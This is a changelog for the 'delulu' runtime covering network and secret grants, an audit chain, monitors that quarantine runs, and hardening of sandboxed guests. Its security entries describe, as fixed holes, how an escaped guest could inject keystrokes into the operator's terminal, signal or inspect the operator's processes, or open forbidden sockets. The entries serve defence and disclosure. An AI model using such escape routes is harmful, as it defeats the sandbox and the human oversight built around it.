### the archive's notices and bill of materials, 2026-10-17

- **Changed (D-V2-145): the Rust source is formatted by rustfmt** (`rustfmt.toml`, checked in CI). Contributors run
  `cargo fmt --all`. No behaviour changes.

- **Added (D-V2-143): every toolchain archive carries `THIRD-PARTY-NOTICES.txt` and `SBOM.cdx.json`** — the licence and
  notice texts of every crate the binary links, the C code they bundle and the Rust standard library, and the same crates
  as a CycloneDX bill of materials, generated for the archive's target from the build's own graph. Packaging now refuses
  to build an archive without `LICENSE`, `NOTICE`, `TRADEMARK.md`, `README.md`, `CHANGELOG.md` or `SECURITY.md`, or with
  a linked crate whose licence it cannot show.
- **Changed (D-V2-144):** the release's build and attestation run in a reusable workflow (`release-build.yml`), so an
  archive's provenance names it as the signer.

### network grants scoped to paths, 2026-10-17

- **Added (P9-05 (b), D-V2-139): a path can be narrowed, never widened.** A delegation can narrow a host to its paths —
  `grants delegate --parent g_X --net api.example.com/v1/**` under a node granted `api.example.com` — and the reverse is
  refused (DL0802, its repair the narrower entry). A program may ask for less than it was granted:
  `root.http(["api.example.com/v1/**"])` runs under `--grant net=api.example.com`. `grants diff` reports a path only when it
  reaches more (`scope_expansion` for the whole host or a sibling path, `special_use_reach` likewise), never a narrower
  one. `grants delegate --net` and `grants certify --net` refuse an entry the grant grammar refuses, in words.
- **Added (P9-05 (a), D-V2-138): a `net` grant may name the paths it reaches.** `--grant net=api.example.com/v1/**` (and
  `net.special=HOST/PATTERN`) lets a program fetch from that host only under `/v1`: a pattern's segments are literals, `*`
  (exactly one segment) or `**` (the rest, only last). The program asks for the same scope —
  `root.http(["api.example.com/v1/**"])` — and a request outside it is refused at the call (DL0904, saying whether the host
  or the path is outside), as is a redirect out of it (the run report's `not-allowlisted`). Where a path scope decides, a
  path a server could read another way — a `.` or `..` segment, `//`, a `;`, an escaped `/`, `\`, `.`, `%` or `;` — is
  refused, never matched; a pattern spelled so is refused at the grant. A plain `net=HOST` still reaches every path. The
  special-use rule reads the host part, so `net=127.0.0.1/x/**` is refused like `net=127.0.0.1`, with the `net.special=`
  repair. Under `--broker daemon` the grant means the same, and a secret is never fetched from the broker for a path outside
  the scope; `delulu sandbox policy --format openshell` refuses a path-scoped grant rather than export its host alone.

### a secret's audience in the grant tree, 2026-10-15

- **Fixed (NET-WILDCARD-1, D-V2-136): a pattern `net` grant now means the same under `--broker daemon` as embedded.**
  `--grant net=*.example.com` let an embedded run reach `api.example.com` and refused the same run under the daemon
  (DL0904, "does not grant `api.example.com` in scope `net`"): the broker compared the host by exact string. It now reads the
  pattern with the runtime's own matcher (a host strictly below the suffix, at a dot; never the apex).

- **Added (P9-04 (e), D-V2-135): `delulu authority FILE --json` names where a program sends each secret** — a
  `secret_destinations` array (only when it sends one): for every `http.get_with_secret` call, the secret's grant name and
  the destination's `host:port` as far as the source shows them, `null` when it does not (a computed URL, a secret passed
  in as a parameter), never a guess. The audience to grant is read off it: `--grant secret:NAME@HOST:PORT=…`.

- **Added (P9-04 (d), D-V2-133): a delegation says where a secret may go.** `delulu grants delegate --secret NAME --secret-to
  NAME@HOST[:PORT]` (repeatable — one origin a flag) gives the node's secret an audience; a child may name fewer origins, never
  another (DL0802, the intersection its repair); `grants inspect --json` and `grants list --json` show it as `secret_to`
  (`NAME@host:port`, only when there is one). A `--broker daemon` run's node now keeps the audience its `--grant
  secret:NAME@HOST=…` named (it was dropped). `grants diff g_OLD g_NEW` reports a wider audience as `secret_reach_expansion`.
  A `--secret-to` for a secret the delegation does not name, or one with a path, a wildcard or an upper-case host, is refused
  in words.
- **Added (P9-04 (d), D-V2-134): a `--broker daemon` or `--lease` run can send a secret.** `http.get_with_secret` of a
  broker-held secret asks the broker for the bytes for the one origin the request names — only if the run's node names
  `NAME@host:port` for it — after everything else about the request has been judged; the bytes go to the run's network
  client, never to a program value, and the audit chain records a `send` naming the secret and the destination, never the
  bytes. A delegated (leased) holder's send is guarded like a declassification: `delulu guard request g_NODE --use
  declassify:NAME@host:port --why "…"`, then a person's `guard approve` — a permit for one destination does not buy another;
  a Guard rule or permit on the secret's NAME (`declassify:NAME`) covers every send of it, and a seal on it refuses them
  all (D-V2-137). A request to another origin, or with a header no request may carry, is refused before the broker is asked.
  `delulu audit export --format ocsf` names an allowed `send` as HTTP Activity (4002), its destination the event's
  `dst_endpoint`.

### a secret in a request, only to where its grant says, 2026-10-14

- **Fixed (MAP-HANDLE-1, D-V2-132): `Secret.map` under `--broker daemon` or `--lease` ran its function over an EMPTY
  string** — the secret's bytes are the broker's and never in the program's process — so `s.map(f).expose(d)` printed
  `f("")`, a made-up value, and exposed it with no broker gate or record. It is now refused (DL0904) before the function
  runs, naming the ways out: `expose` under `Declassify` (through the broker), then transform; or embedded custody.

- **Added (P9-04 (b)/(c), D-V2-131): `Cap[Http].get_with_secret(url, headers, header, secret)`** sends a `Secret[Str]` as one
  header's value — with no `Declassify`, because the program never reads the bytes — and only to the secret's
  **audience**, a new form of the secret grant: `--grant secret:NAME@HOST[:PORT][,HOST[:PORT]…]=VALUE` (or `=env:VAR`).
  The URL's host and port must be in the audience, or the request is refused before anything is resolved (the program is
  told `Refused`; the operator `[egress: audience]` and `reason: "audience"` in the run report); a secret granted with no
  `@` is sent nowhere. The secret's header is held to every header rule; a redirect to another host or port drops it with
  the other headers; `Secret.map` keeps the audience; the report's hop names the secret it carried (`secret`), never its
  bytes. Not yet under `--broker daemon` or `--lease` (refused DL0904, naming the way out — P9-04 (d)), in a `--sandbox`
  guest (no secret crosses the channel), or under `--engine wasm` (no `http`). `PRIM_TABLE_VERSION` 7: a `.dpx` built
  against 6 is refused DL1503 and rebuilt.
- **Changed: a secret's name can no longer hold `@`.** In `secret:NAME@…=VALUE` everything after the first `@` is the
  audience; a grant that relied on an `@` inside a name now names a different secret (the program's `root.secret` faults
  DL0703, in words).
- **Added: `delulu grants diff` reports `secret_reach_expansion`** when NEW lets a secret OLD grants be sent to a host or
  port OLD's audience for it does not name (between two grant files; two lease nodes wait for P9-04 (d)).

### a refused operation says so in the trace; rustls 0.23.46, 2026-10-14

- **Fixed (RW 4.62): `--trace-effects` listed an operation that was refused as if it had happened.** A trace record is
  the operation's DISPATCH; when it was then refused — by the broker's custody (a revoked lease, a guarded or sealed use),
  by the broker's refusal of `expose` or `verify`, or by the effect itself (a path outside the capability) — nothing
  followed it. Now the next record is `<method>.refused`, with the same effect and the code and its words (the code alone
  where a secret was involved). Both engines write it (D-V2-129) — and the WASM engine now traces a refused console, clock
  or rand use, and a refused path, at dispatch as the interpreter does, so the two traces are identical (RW 4.64).
- **Security (dependencies): `rustls` 0.23.45 → 0.23.46** for RUSTSEC-2026-0346, -0347, -0348 and -0349 (published
  2026-10-14). No source change.

### a request with headers, 2026-10-14

- **New (P9-04 step (a)): `Cap[Http].get_with(url, headers)`** — a GET carrying headers (`headers` is a `Map[Str, Str]`).
  Every check `get` makes still holds, and the headers are held to rules of their own before anything is resolved: each
  name an HTTP token, each value printable ASCII with no line break and no whitespace at its ends, no two names that differ
  only in case, at most 32 (a name up to 128 bytes, a value up to 8 KiB, 16 KiB in all) — and none of the headers the
  runtime owns (`Host`, `Content-Length`, `Transfer-Encoding`, `TE`, `Trailer`, `Expect`, `Connection`, `Keep-Alive`,
  `Upgrade`, `Proxy-Authorization`, `Proxy-Connection`, `Accept-Encoding`). A refused header is `Err(Refused)` to the
  program and reason `header` to the operator; nothing is connected. The headers go only to the host and port the URL
  names — a redirect elsewhere drops them — and the run report lists, per hop, the NAMES of the headers it carried, never
  a value. A sandboxed guest's headers cross to its host, which sends them. The primitive table's version is now 6: a
  `.dpx` built against version 5 is refused with DL1503 and rebuilt (D-V2-128).
- **Changed:** the operator's note for a request that was not delivered reads `note: the request to `URL` was not
  delivered: …`, for `get` and `get_with` alike.

### a busy broker no longer kills a healthy monitor, 2026-10-13

- **Fixed (DEADMAN-BUSY-1): a monitor's dead-man fired while the broker daemon, not the monitor, was busy.** The daemon
  answers one request at a time; while it was held on one (for example, one waiting for the audit chain another writer held),
  the beats a healthy `delulu monitor watch` sent in time waited behind it, and its dead-man revoked the monitor's node and
  every run under it. A beat is now judged by when it reached the daemon, and a monitor waiting on the daemon beats from a
  thread of its own; and its first period starts when the arming is answered, not before its record was written. A dead,
  killed or stopped monitor is still quarantined as before (D-V2-127).

### `delulu grants auto-approve`, 2026-10-13

- **New (P9-03): `delulu grants auto-approve --parent g_ID [--ttl D]`** — the operator's standing delegation is a node:
  every pending proposal whose mint is within it is approved under it, each other one left pending with its code and what
  `grants diff` finds it adds beyond the node. It never takes the owner code (`--owner` is refused, `DELULU_GUARD_OWNER` is
  not read): guarded authority is approved by a person, one proposal at a time. Revoking the node revokes everything it
  approved. Exit 0 when nothing is left pending, 1 when something is (D-V2-126).

### proposals filed, approved and rejected, 2026-10-13

- **New (P9-03): `delulu grants propose REPORT --node g_ID`** files the proposal with the broker as the request of the node the
  refused run held. It grants nothing. A grant a lease node cannot carry (a sensor, a compute device) is proposed and NOT
  filed, said in `not_filed`, exit 1 (D-V2-125).
- **New: `delulu grants proposals`** — each proposal: what it asks, the proposer's own account of its refusal (shown as data),
  what an approval would mint now, and its answer.
- **New: `delulu grants approve pp_ID --parent g_ID [--ttl D] [--owner CODE]`** — a delegation, under the approver's own node,
  of the proposer's authority joined with what it asked, bounded by `⊑` and the Guard as `grants delegate` is: a node cannot
  approve its own widening (DL0802), and a revoked or expired proposer's ask is not approved. The proposer's node is never
  changed; the approval prints a new lease token, and the program is re-run under it.
- **New: `delulu grants reject pp_ID --reason ".."`** — the reason is kept for the proposer, in `grants proposals --json`.

### `--within` and `grants propose` for a package, 2026-10-13

- **New: `delulu authority DIR --within BOUNDARY` answers for a package directory** — the package's requirement list, the
  one `authority DIR --grants` names, decided against the boundary as for a file; the counterexample's call named in its
  module's file. It refused a package before. A `.dwx` is still refused (D-V2-124).
- **New: `delulu grants propose REPORT` reads a package run's report** — the refused call found in the flattened text the
  run executed, and its requirement proposed (D-V2-124).

### `delulu grants propose REPORT`, 2026-10-13

- **New (P9-03): `delulu grants propose REPORT`** — the narrowest grant for the call a refused run was refused at, read
  from the run's `--report-out` report (ordinary or sandboxed) and the program's source: that call's own static
  requirement, as `authority --grants` names it. It grants and stores nothing. Exit 0 with a proposal; 1 with none, and
  why — a computed scope, a refusal a grant does not answer, a program that changed since the run (D-V2-123).
- **Fixed: a refused run's report was never checked against the `run-report` schema** — the schema test ran only
  programs that succeed. Both kinds of refused report are now validated.

### a sandboxed run's report records the host's refusal, 2026-10-13

- **Fixed: `delulu run --sandbox --report-out F` recorded no diagnostic for a refused run** — the host wrote
  `diagnostics: []` and the refusal reached only the guest's standard error. The host now records its own refusal of the
  call that ended the run — its code and words, at the call the guest's request named — as the ordinary run's report does
  since D-V2-121: the same code, message and span, in the same file (a package's flattened text named as the ordinary run
  names it). A guest's own fault (an assertion) is the guest's word and stays out of the host's report (D-V2-122).

### a refused run's report records the refusal, 2026-10-12

- **Fixed: `delulu run --report-out F` recorded no diagnostic for a refused run** — `diagnostics: []`, while the refusal
  (DL0703, say) reached only the terminal. The report now carries the fault that ended the run with the call's span, so a
  tool can tell which call was refused and compute the narrowest grant from it (D-V2-121, P9-03's first step).

### `delulu grants diff OLD NEW`, 2026-10-12

- **New (P9-02): `delulu grants diff OLD NEW`** names what a change of grant set ADDS — OLD and NEW are files of grants, one a
  line — by category and with no severity grade: `effect_expansion`, `scope_expansion`, `special_use_reach` and
  `device_reach_expansion` (a device OLD does not name, or a wider envelope). It asks no broker. Exit 1 when the change adds
  anything, 0 when it adds nothing; `--json` lists each finding with its grant and why (D-V2-119).
- **New: `delulu grants diff g_OLD g_NEW`** compares two lease nodes through the broker that holds them — the same categories,
  and `budget_expansion` for a budget the old node does not bound (D-V2-120).

### `delulu authority FILE --within BOUNDARY`, 2026-10-12

- **New (P9-01): `delulu authority FILE --within GRANT…` / `--within-file FILE`** asks whether everything a program asks for
  is inside a boundary written in the `--grant` grammar — the boundary is only checked against, never granted. The answer is
  `within` (exit 0), or `exceeds`, `unsupported` or `inconclusive` (exit 1), with each request named and the line of code that
  makes it; `--json` carries it under `authority.within` (`result`, `boundary`, `counterexample`, `findings`, `coverage`,
  `requests`). Each request is decided exactly as `run --grant BOUNDARY` would decide it at that call; a scope the source
  computes is never answered `within` unless the boundary bounds its whole kind (D-V2-118).
- **Fixed (SECRET-HIDDEN-1): a program that reads a secret under a computed name** got no secret line from `delulu authority
  --grants` (`secrets: []`), while running it refused DL0703 at that call. The list now carries `--grant secret:NAME=VALUE`
  beside the names it can read.

### a run report says when a guest's devices never started, 2026-10-12

- **Fixed (RW 4.60): a sandboxed run whose guest never asked its host for anything said nothing about its devices** — no
  `devices` entry at all, so "nothing happened to the arm" and "the arm was never started" read the same. Each planned device
  is now journaled `device.not-started` in the report's `devices` (D-V2-117).

### `delulu monitor watch --rule break-glass`, 2026-10-12

- **New: `--rule break-glass`** for `delulu monitor watch`: the monitor quarantines a run under its node that runs under a
  break-glass ticket — outside the sandbox the host requires. A lease run that breaks the glass now records its use on its own
  node (`break-glass-run`) once its lease is redeemed and before its program runs; if that record cannot be written the run
  does not run (D-V2-116).

### no broker operation is answered as recorded when its record was lost, 2026-10-12

- **Fixed (RW 4.61): when another writer held the audit chain too long, twelve broker daemon operations answered success with
  no audit record.** One that loosens custody is now undone and refused (DL1401): `guard policy set` lowering a tier and
  `guard policy unset` removing a rule (the policy is left as it was, on disk too), `guard approve` (no permit is minted and
  the request is pending again), a monitor's dead-man disarm (it stays armed), a lease redemption (the token stays unspent)
  and `grants renew` (the deadline stays). One whose answer would claim a record is refused: `guard request` (ask again), a
  monitor's dead-man arming (`monitor watch` stops before it watches) and `Secret.map`. One that tightens custody stays in
  force and says the chain lacks its record: a new or raised guard rule, `guard deny`, `guard permits revoke` and `broker
  rotate-key` (D-V2-115).

### a guard bypass is never in force without its record, 2026-10-11

- **Fixed (RW 4.61): when another writer held the audit chain too long, `delulu guard bypass on` answered `ok` and the bypass was
  in force with no audit record.** It is now refused (DL1401) and the guard stays in force; `guard bypass off` still turns the
  bypass off and says the chain lacks its record (D-V2-114). Under contention a monitor's dead-man or the guard's other edits may
  still answer success for a lost record (RW 4.61, open).

### `delulu monitor watch --rule special-use`, 2026-10-11

- **New: `--rule special-use`** for `delulu monitor watch`: the monitor quarantines a run under its node the first time the
  run's fetch is refused for reaching a loopback, private, link-local or metadata address (D-V2-113). Use it beside
  `envelope` and `denies=N/MS`.

### a refused fetch is in the audit chain, 2026-10-11

- **Fixed (RW 4.46): under the broker daemon, a fetch the egress client refused** — a granted name that resolved to a
  loopback or private address, a URL carrying userinfo, a redirect off the grant — **was recorded only as an allowed use of
  its host.** The chain now holds a `use deny` record for each such refusal, citing the `allow` it overrides, with
  `refused_by: egress` and the reason (`special-use`, `userinfo`, …), so `delulu audit` and a monitor see it (D-V2-112) —
  every refusal of a run, however many requests came before it. A network failure (a timeout, a TLS error, an HTTP status)
  is not recorded as a refusal.

### a lost device-refusal or adoption record is never answered as success, 2026-10-11

- **Fixed (RW 4.58): when another writer held the audit chain too long, a device command the run's envelope refused was
  reported to the broker as recorded when it was not**, so no warning said the chain lacked it; it is now said once on stderr.
  **`delulu grants adopt` could take 20 s and time out** while the adoption still happened; an adoption whose record could not be
  written is now refused (DL1401) within one wait, and the certificate can be adopted again once the chain is free. Every daemon
  operation now waits for a busy audit chain at most once — an e-stop's revoke at most 5 s, where it could wait 10 s (D-V2-111).

### a sandboxed program's own check no longer costs it its first heartbeat, 2026-10-11

- **Fixed (RW 4.59): under `--sandbox`, a control program whose check took longer than its actuator's `heartbeat_ms` lost the
  actuator before its first command** (`REVOKED … (missed-heartbeat)`), where the same program run without `--sandbox` commanded
  it. A guest's devices now start at its first request after it is sent the program — as an ordinary run's start after its
  check, just before `main` (D-V2-110). A guest that never asks for anything never starts them, and its device grants are
  revoked at the run's end all the same.

### a lost audit record is never answered as success, 2026-10-10

- **Fixed (RW 4.58): when another writer held the audit chain too long, `delulu grants revoke` printed `ok … (audit seq N)` for a
  record that was never written**, and a new grant could be created with no record of it. A revoke still takes effect, but now
  warns that the chain does not hold it and exits 1 (`--json`: `unrecorded`); a grant whose creation could not be recorded is
  refused and withdrawn.

### a plugin's revoke stops its running export, 2026-10-10

- **Fixed (RW 4.56): `delulu grants revoke` of a plugin's grant did not stop an export that was already running** — a plugin
  driving an arm in a loop kept commanding it (96 of 120 commands after the revoke), though the command said the revoke takes
  effect before the next use. It does now: the export's next actuator command is refused as an e-stop refuses one, and any other
  effect ends it.

### a closure's names are its own module's, 2026-10-10

- **Fixed (RW 4.55, CLOSURE-SCOPE-1 — security): a callback passed to a Verified plugin export called the PLUGIN's function of
  the same name**, with the capabilities the callback had captured — a plugin with no grant could write a file of its choosing,
  or read a secret, through a host callback. A closure now resolves its names in the module that built it, whoever calls it; a
  closure a plugin returns runs the plugin's functions, not the host's.

### a dead monitor stops its runs, 2026-10-10

- **Added (P8-04 step 5, D-V2-106): `delulu monitor watch --on-monitor-death quarantine|continue` and `--death-after MS`.** A
  monitor arms a dead-man on its own node in the broker daemon and beats it every poll; if it is killed, stopped or hangs, the
  broker revokes its node — every run under it — within the period (by default the larger of 2 s and eight polls), and the
  revocation's audit record says it was the monitor's silence. `quarantine` is the default; `continue` lets runs outlive their
  monitor. A watch ended by `--for` disarms (recorded). The beat needs a key only the monitor holds; on Linux the monitor's memory
  is closed to other processes of the same user.
- **Changed:** a monitor whose node is no longer in the broker's tree (the broker was restarted) now ends with an error instead of
  watching nothing; one whose node its own dead-man revoked exits 1 and says so.

### a plugin's grant ends with its run, 2026-10-10

- **Fixed (RW 4.51): after a run under `--broker daemon` that loaded a plugin, `delulu grants list` still showed the
  plugin's grant as live** — a grant nobody held. It is revoked when the run ends now, as a run's device grants already were.

### the audit chain: true references under contention, and a chain that survives midnight, 2026-10-10

- **Fixed (RW 4.48): with sandboxed runs writing beside the broker daemon, a node's or an answer's audit seq could name
  another writer's record** (a `sandbox-death` where the node's own `issue` belonged — 2 or 3 in 72 parallel runs). The
  daemon now holds the chain from the moment it hands out a seq until its record is written; the references are true.
- **Fixed (AUDIT-DAY-1): a chain written across midnight could read as broken.** A record stamped just before midnight but
  written just after another writer's post-midnight record was filed in the earlier day's file, and `delulu audit verify` —
  and the daemon, which then refuses what it cannot record — reported the chain as truncated. A record is now filed with the
  chain's newest day when its own is older; it keeps its own time stamp.

### plugins under the broker daemon; a plugin's effects governed as its host's are, 2026-10-10

- **Fixed: no plugin could be called under `--broker daemon`** — every `p.get` answered `Revoked` because the daemon was
  never asked whether the plugin's grant was still live. It is asked on every call now, so `unload` and `grants revoke`
  still kill a retained callable, and a live one works.
- **Fixed (RW 4.50): a plugin export's effects now answer to the host's broker and devices.** An actuator a host hands an
  export now meets the run's device broker — its lease and `rate_hz` — instead of being reported as commanded without
  reaching a device; and under the daemon each of a plugin's uses is checked and recorded in the audit chain, as the host's
  own use of the same capability is.

### an actor's effects are governed as `main`'s are, 2026-10-10

- **Fixed (RW 4.47): effects performed inside an actor now answer to the run's broker and devices.** Under `--broker daemon`
  or `--lease`, an actor's uses are checked against the broker and recorded in the audit chain, and revoking the run — or
  the device's node, the e-stop — stops them as it stops `main`'s. In every mode an actor's actuator commands now reach the
  run's device broker (its lease, `rate_hz` and dead-man) instead of being reported as commanded without reaching a device,
  and an actor's `dispatch` reaches the bound compute adapter instead of answering `NoAdapter`. A program whose actors
  command faster than the grant's `rate_hz` now sees those commands refused, as `main`'s always were.

### the monitor never quarantines its own node; a known gap for actors, 2026-10-09

- **Fixed: `delulu monitor watch --rule denies=N/MS` could revoke its own node** — and so every run under it — when the
  monitor's node itself had a request refused (for example a delegation wider than it holds). Only runs under the node are
  judged now.
- **Known, not yet fixed (RW 4.47):** under `--broker daemon` or `--lease`, effects performed inside an **actor** are not
  checked against the broker and not recorded — revoking the run does not stop them, and an actor's actuator command is
  reported as commanded without reaching a device. Until this is fixed, do not rely on revocation or the audit chain for a
  program's actors.

### fixed: a plain-`http://` fetch under the broker daemon, 2026-10-09

- **Fixed: `http.get("http://…")` under `--broker daemon` (and in every `--lease` run) killed the program** with
  ``DL0904 … does not grant `http` in scope `net` ``. Only `https://` is ever fetched, and without the daemon such a call
  returns `Err(Refused)` — the value your program can handle. It now returns that value under the daemon too, sandboxed
  or not, and the audit chain no longer records a refused use of a host called `http`.

### V2 P8-04: an out-of-band monitor quarantines a run that misbehaves, 2026-10-09

- **New: `delulu monitor watch --node g_ID --rule envelope|denies=N/MS [--poll MS] [--for MS] [--json]`.** Mint a monitor
  node with `delulu grants delegate`, delegate each run's lease under it (`grants delegate --parent g_ID`), and start the
  monitor: it reads the audit chain as it is written and, when a rule fires on a run under its node — `envelope` (any
  envelope refusal) or `denies=N/MS` (N refusals within MS milliseconds) — it **quarantines that run** by revoking its
  node. The run's devices park (their declared fail-state engages) and the program is ended. Other runs under the same
  monitor keep going.
- The broker lets a monitor stop only runs **under** its node — never a sibling's, never its parent's — and the revocation's
  own audit record says what the monitor saw: the rule, the count, the window and the records it judged.
- It is a second, slower line beside each run's own dead-man, not a replacement for it; a quarantine was measured at
  13 ms after the triggering refusal was recorded, at a 25 ms poll. What happens when the monitor itself dies is not built
  yet.

### V2 P8-04 (first step): the audit chain records a device command its envelope refused, 2026-10-09

- **Fixed: a device command your actuator's envelope refused was recorded in the audit chain as allowed.** The broker
  records `use allow` when it confirms your run may command the device; the envelope then judges the command's values in
  your run. Until now that refusal reached only the run's standard error, so `delulu audit query` showed every refused
  command as an allowed use. Each refusal is now a `use` record with decision `deny`, carrying `refused_by: envelope`,
  `DL1904`, the reason your program was told, and `overrides_seq` — the `allow` it overrides. Ordinary and `--sandbox`
  runs alike. If the broker cannot record it, the run says so once and carries on (the command is refused either way).
- **Fixed the same day: the audit chain's `seq` could repeat.** The broker daemon counted from 1 every time it started,
  and a sandboxed run numbered its own records beside it, so `audit export --since SEQ` could return a record twice or
  skip one — a revocation among them. Every record's seq is now settled under the log's append lock, unique and
  increasing; a daemon that restarts continues the chain's numbering; and a revoked node's "revoked by audit seq N" names
  the record that is there. A chain written before this keeps its repeated seqs (export it whole once).

### V2 P8-03: the reference simulator can be run as a device, 2026-10-05

- **New: `delulu device sim [--seed N] [--actuator DEVICE:dim=lo..hi,...] [--sensor NAME] [--json]`** runs the in-tree
  simulator as a *device* on its standard input and output, speaking the `CMD`/`READ` line protocol a driver's transport
  writes. Point a hardware run's `--adapter-transport` at it and the whole chain works end to end with no hardware: your
  program, the host's envelope and lease, a signed Verified driver computing frames, and a device that answers them.
- The bounds you give the bench are the **device's own limits**, not the run's grant: give it a narrower range than the
  grant and you have simulated a hard stop. The host's envelope refusal never reaches the device at all, so a refusal
  that comes back from the bench is the hardware's — and the run says which it was.
- `--json` describes the bench instead of serving it. It models no physics, nothing physical moves, and it says so.
- The simulator is now `delulu_runtime::sim`, shared by the broker and the device process, so an in-process `sim` run and
  a run through the device process read the same numbers from the same seed — asserted by a test.
### V2 P8-02: a hardware driver may be a signed Verified plugin, 2026-10-05

- `delulu run --broker-profile hw:NAME --adapter-dpx FILE --adapter-transport CMD --adapter-signer HEX` runs a driver
  whose LOGIC is a Verified-class plugin: its bytes are read once, its embedded signature must verify under the key you
  pinned, its code is re-proved by the checker, and the code interpreted is the code those checks were made on — so
  nothing is started by name. The plugin holds no authority and its four exports are pure (`encode_command`,
  `decode_command`, `encode_read`, `decode_read`): it computes the frames your device speaks, and the host's transport —
  the process you name — is the only part that touches the machine. The envelope is still checked against the grant
  before the driver is called at all, so a driver can refuse more and never permit more.
- A driver that is not signed by the pinned key (`DL1510`), not signed at all (`DL1511`), not a Verified plugin of this
  API (`DL1507`), or whose code does not re-prove (`DL1504`) is refused before its transport is even started, and the
  decision is recorded with `--adapter-record`. A plugin missing an export, or one whose exports name an effect, is not
  a driver and is refused the same way.
- `examples/line_driver` is the reference driver — the `CMD`/`READ` line protocol as a Verified plugin — and
  `--adapter-dpx` works under `--sandbox` too, so a sandboxed control program drives a device through the host's driver.
### V2 P8-01: a control program runs in a sandboxed guest, 2026-10-05

- **New: `delulu run --sandbox` carries actuators and sensors.** A program that commands an actuator or reads a sensor
  used to be refused under the sandbox ("it uses Actuator. Nothing ran."). It now runs as a jailed guest holding a handle
  and nothing else; the host performs every `command` and `read` against the run's device broker with the same envelope,
  rate limit, lease, dead-man, e-stop and fail-state an ordinary run has, and tells the program exactly what an ordinary
  run would (`Envelope`, `LeaseRevoked`, `NoDevice`). Each refusal is also a line in the report's `sandbox.denied`. The
  device flags apply under the sandbox — `--broker-profile`, `--approved` (the DL1905 sign-off gate binds before any
  guest or driver starts), `--adapter-cmd` and the adapter's provenance flags, and the simulator's `--sim-step` and `--signoff` (a
  sign-off is written only for a guest that ran its program and exited 0). The same holds at level 2 (`--isolation
  microvm`). A sandboxed run's report carries its devices' journal — each lease revoked and fail-state engaged, with
  the device, when and why — as `devices` (it has no trace). A guest that stops commanding its device loses it on the host's watchdog, whatever it says to the host
  otherwise (D-V2-95). Accelerators (`Compute`) are still refused under the sandbox.
- **Changed: a hardware run's own flags are refused without a hardware run.** `--approved`, `--adapter-cmd`,
  `--adapter-artifact`, `--adapter-signer`, `--adapter-record` and `--require-signed-adapter` beside a run that is not
  `--broker-profile hw:ADAPTER` used to be accepted and ignored; they now refuse the run (exit 2, naming each), with or
  without `--sandbox` (D-V2-95).

### V2 PS-E-01 (first step): a sandbox guest confirms its boundary before it is sent the program, 2026-09-28

- **Fixed: a sandboxed guest was handed the program before it had confined itself.** The host's first
  frame was the program, and the guest locked itself down and reported what it applied only afterwards —
  so a guest (or an external launcher) that never confined itself still received the program. The channel
  is now `delulu-sandbox-channel/3`: the host opens with this run's generation and no program, the guest
  locks itself down and reports, and only a report the host accepts — known words, first, for this
  generation — lets the program be sent. A guest that does not confirm ends the run (exit 1, in words);
  the report says `outcome.ran: false` (D-V2-56).
- **Every sandboxed run has a generation** — 32 random bytes, at every level — in the run report
  (`sandbox.generation`) and in the audit chain's launch and death records (the death record also says
  whether the guest `confirmed`). An attested run's nonce is its generation.
- **Every sandboxed run reports its boundary's five properties** (`sandbox.properties`): filesystem
  confinement, egress confinement, privilege floor, host loss ends the guest, resource ceiling — each
  `established` (by what), `absent` (why) or `unknown` (an external launcher's), answered from the same
  posture the report carries. Reported only: no profile refuses on them yet (D-V2-57).
- **Fixed: an external launcher outlived a host that was killed** (Linux). It now carries the same death
  signal as a jailed guest (PS-E-02). What the launcher started — a container — remains the launcher's
  to end.
- **Fixed: on macOS a sandboxed guest that was computing outlived a host that was killed** — until its
  processor-time ceiling, five minutes by default — and so did an external launcher. A watcher process
  outside the guest now ends it (and the launcher) when the host is gone, and the report claims "killed
  with the host" only once the watcher is armed (`host_loss_ends_guest` is now established on macOS)
  (D-V2-60).
- **Fixed (security, PS-E-03 H5): on Linux kernels before 6.2 a sandboxed run's report claimed file writes
  denied** where Landlock could not stop truncation, and `hostile-agent` ran there. Such a report now says
  writes are not confined, and `hostile-agent` refuses (D-V2-66).
- **Fixed (security, PS-E-03 H10): a Linux guest that escaped its interpreter could change the operator's
  other processes** — their resource limits, priority, CPUs, scheduling class and I/O priority. Refused
  now; it may read only its own limits (D-V2-65).
- **Fixed (security, PS-E-03 H9): a Linux guest that escaped its interpreter could signal the operator's
  other processes** — one, its own process group (its host among them), or all of them with `kill(-1)`. It
  may now signal only itself (D-V2-64).
- **Fixed (security, PS-E-03 H8): a Linux guest that escaped its interpreter could type into the operator's
  terminal.** It shares the host's session, so the terminal was its controlling terminal, and `TIOCSTI`
  pushed keystrokes into it — for the operator's shell to run after the run. Refused now (D-V2-63).
- **Fixed (security, PS-E-03 H4): on Linux a serving host was open to its own user.** Any process of the
  same user could read a sandboxed run's host's environment (and, where Yama is off, its memory) through
  `/proc` while it held the run's custody. The host is now non-dumpable from the moment its guest is
  launched (D-V2-62).
- **Fixed (security, PS-E-03): a Linux guest that escaped its interpreter could still reach past its
  boundary.** An escaped-guest witness, applying exactly the guest's own lock-down, could create UDP,
  netlink and Unix sockets and connect to the operator's own socket; read the operator's other processes'
  environment and command line through `/proc`; open the operator's terminal for reading; and make
  `memfd`, `io_uring`, `userfaultfd`, `pidfd` and new-mount-API calls and a user namespace through
  `clone`. Each is now refused (a guest needs none of them once it holds its channel), and a report says
  `network: only the channel` only when every new socket is refused — until now Linux reports said it on
  the strength of a TCP-only rule (D-V2-61).
- **Fixed: on Windows an external launcher outlived a host that was ended.** It now joins a Job Object
  whose only limit is kill-on-close, so it — and what it started inside the job — ends with the host.
  Nothing else is imposed on it, and nothing is claimed: the level stays 3 (D-V2-60).
- **An external launcher's guest no longer vouches for itself in the report.** At L3 the words the guest
  says it applied to itself are reported as `sandbox.guest_reported` — its own word — and no longer
  appear among `host_guarantees` or in the posture (RW 4.31).
- **`--sandbox-profile hostile-agent` refuses a boundary that lacks any of the five properties** — before
  the program is sent, with DL1408 (exit 2), naming what is missing and the ways out. On macOS's jailed
  guest (no read confinement, memory ceiling or death signal) and with an unattested external launcher it
  now refuses; on Linux, Windows and the microVM it runs as before. `contained` and `dev` are unchanged
  (D-V2-59).
- **Fixed (found by a red-team pass on the new channel, each re-run by the head chef first):** a guest
  whose channel failed was waited for rather than ended, so a lingering launcher could hold the host
  indefinitely; `outcome.ran` said "confirmed" where it must say "sent"; a guest's refused words reached
  the terminal, the report and `audit query` raw (line breaks, terminal escapes, forged rows) and
  unbounded (a 10 MB word became a 20 MB chain); an external launcher's input had no write deadline and
  its output an unbounded queue. A failed conversation now ends the guest (10 s grace after a goodbye),
  `ran` is true only once the program was sent, a guest's text is escaped and bounded, the pipes are
  bounded both ways, and a program larger than the channel carries is refused before launch (D-V2-58).
